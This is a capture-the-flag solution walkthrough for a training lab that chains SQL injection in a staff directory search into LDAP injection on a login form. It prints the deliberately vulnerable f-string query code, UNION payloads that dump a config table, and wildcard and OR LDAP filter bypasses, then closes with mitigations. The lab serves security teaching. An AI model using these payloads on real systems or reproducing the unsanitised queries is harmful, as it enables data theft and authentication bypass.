# SOLUTION — ID-Networkers Combined Lab 1

> ⚠ **SPOILER WARNING** — This document contains the full attack walkthrough.
> Do not read this until you have attempted the lab yourself.

---

## Flag

```
FLAG{ch41n3d_4tt4ck_sqlx_2_ld4p_pwn3d}
```

---

## Phase 1 — SQL Injection (Staff Directory)

The search form at `/phase1` passes user input **directly** into an SQL query
via Python f-string interpolation:

```python
sql = (
    "SELECT id, name, department, email, phone "
    "FROM staff "
    f"WHERE name LIKE '%{query}%' OR department LIKE '%{query}%'"
)
```

There is **zero sanitisation** — classic SQL Injection.

---

### Step 1 — Confirm the vulnerability

Enter a single quote in the search box:

```
'
```

You should receive an **SQLite error** — proof the input is interpreted as SQL.

---

### Step 2 — Determine the column count

We need to match the number of columns in the original `SELECT` (5 columns:
`id, name, department, email, phone`).

```
' UNION SELECT 1,2,3,4,5--
```

If successful, a row with values `1 | 2 | 3 | 4 | 5` appears in the results
table. If you get a *"SELECTs to the left and right of UNION do not have the
same number of result columns"* error, adjust the count.

---

### Step 3 — Enumerate database tables

Query SQLite's `sqlite_master` to list all tables:

```
' AND 1=2 UNION SELECT 1,name,sql,'','.' FROM sqlite_master WHERE type='table'--
```

> `AND 1=2` suppresses the normal staff results so only the injected rows
> appear.

**Expected output (in the NAME / DEPARTMENT columns):**

| NAME         | DEPARTMENT (shows `sql`)                                  |
| ------------ | --------------------------------------------------------- |
| staff        | `CREATE TABLE staff (id INTEGER PRIMARY KEY …)`           |
| **ldap_config** | `CREATE TABLE ldap_config (id … setting_key … setting_value …)` |

The hidden table `ldap_config` is now discovered.

---

### Step 4 — Exfiltrate LDAP configuration

```
' AND 1=2 UNION SELECT id,setting_key,setting_value,'','.' FROM ldap_config--
```

**Results:**

| NAME (setting_key) | DEPARTMENT (setting_value)                |
| ------------------- | ----------------------------------------- |
| ldap_host           | openldap                                  |
| ldap_port           | 389                                       |
| bind_dn             | cn=admin,dc=idnetworkers,dc=lab           |
| base_dn             | ou=people,dc=idnetworkers,dc=lab          |
| **admin_uid**       | **svc_admin**                             |
| **auth_filter**     | **(&(uid=%s)(roomNumber=%s))**            |

**Key intelligence gathered:**

1. **Admin UID:** `svc_admin` — this is the account holding the flag.
2. **Auth filter:** `(&(uid=%s)(roomNumber=%s))` — the LDAP search filter
   used by the login form. Both `%s` placeholders are filled with raw user
   input (username → `uid`, access code → `roomNumber`).

---

## Phase 2 — LDAP Injection (Secure Internal Login)

Navigate to `/phase2`. The login form sends `username` and `accesscode` to
the backend, which constructs an LDAP search filter via f-string:

```python
ldap_filter = f"(&(uid={username})(roomNumber={accesscode}))"
```

There is **no escaping** of special LDAP characters.

---

### Understanding the attack

In LDAP filter syntax ([RFC 4515](https://www.rfc-editor.org/rfc/rfc4515)):

- `(attribute=value)` — **equality** filter (exact match)
- `(attribute=*)` — **presence** filter (attribute exists, any value)

If we supply `*` as the access code, the filter becomes:

```
(&(uid=svc_admin)(roomNumber=*))
```

This reads: *"find an entry where uid equals svc_admin AND roomNumber has any
value."* Since `svc_admin` **does** have a `roomNumber` attribute set, the
filter matches — **regardless of the actual PIN value**.

---

### The payload

| Field       | Value         |
| ----------- | ------------- |
| Username    | `svc_admin`   |
| Access Code | `*`           |

### Result

The application returns the matched LDAP entry's attributes:

```
UID:   svc_admin
Name:  LDAP Service Admin
Email: svc_admin@idnetworkers.lab
Title: System Administrator
Desc:  FLAG{ch41n3d_4tt4ck_sqlx_2_ld4p_pwn3d}   ← THE FLAG
```

---

## Attack Chain Summary

```
┌──────────────────────────────────────────────────────────────┐
│                                                              │
│  1. SQLi in Staff Search                                     │
│     ' AND 1=2 UNION SELECT id,setting_key,setting_value,     │
│       '','.' FROM ldap_config--                              │
│              │                                               │
│              ▼                                               │
│  2. Extract: admin_uid = svc_admin                           │
│              auth_filter = (&(uid=%s)(roomNumber=%s))        │
│              │                                               │
│              ▼                                               │
│  3. LDAP Injection on login form                             │
│     Username:    svc_admin                                   │
│     Access Code: *          (LDAP presence filter bypass)    │
│              │                                               │
│              ▼                                               │
│  4. FLAG{ch41n3d_4tt4ck_sqlx_2_ld4p_pwn3d}                  │
│                                                              │
└──────────────────────────────────────────────────────────────┘
```

---

## Alternative / Advanced Payloads

### Wildcard username (enumerate all users)

```
Username:    *
Access Code: *
```

Filter: `(&(uid=*)(roomNumber=*))` — returns the **first** LDAP entry with
both attributes. Depending on server ordering, this may or may not be
`svc_admin`.

### OR-injection (close the filter, inject OR)

```
Username:    svc_admin)(|(uid=
Access Code: ))
```

Resulting filter string sent to the server:

```
(&(uid=svc_admin)(|(uid=)(roomNumber=)))
```

> ⚠ This may or may not parse correctly depending on the `ldap3` library
> version. The wildcard approach (`*`) is the most reliable.

---

## Mitigations (Teaching Notes)

| Vulnerability    | Fix                                                                 |
| ---------------- | ------------------------------------------------------------------- |
| SQL Injection    | Use **parameterised queries** (`?` placeholders) instead of f-strings. |
| LDAP Injection   | Use **ldap3's `escape_filter_chars()`** on all user input before inserting into filters. |
| Sensitive config in DB | Store LDAP config in environment variables or a secrets manager, not in the application database. |
| Plaintext access codes | Use proper **LDAP bind authentication** (attempt to bind as the user) instead of filter-based password comparison. |
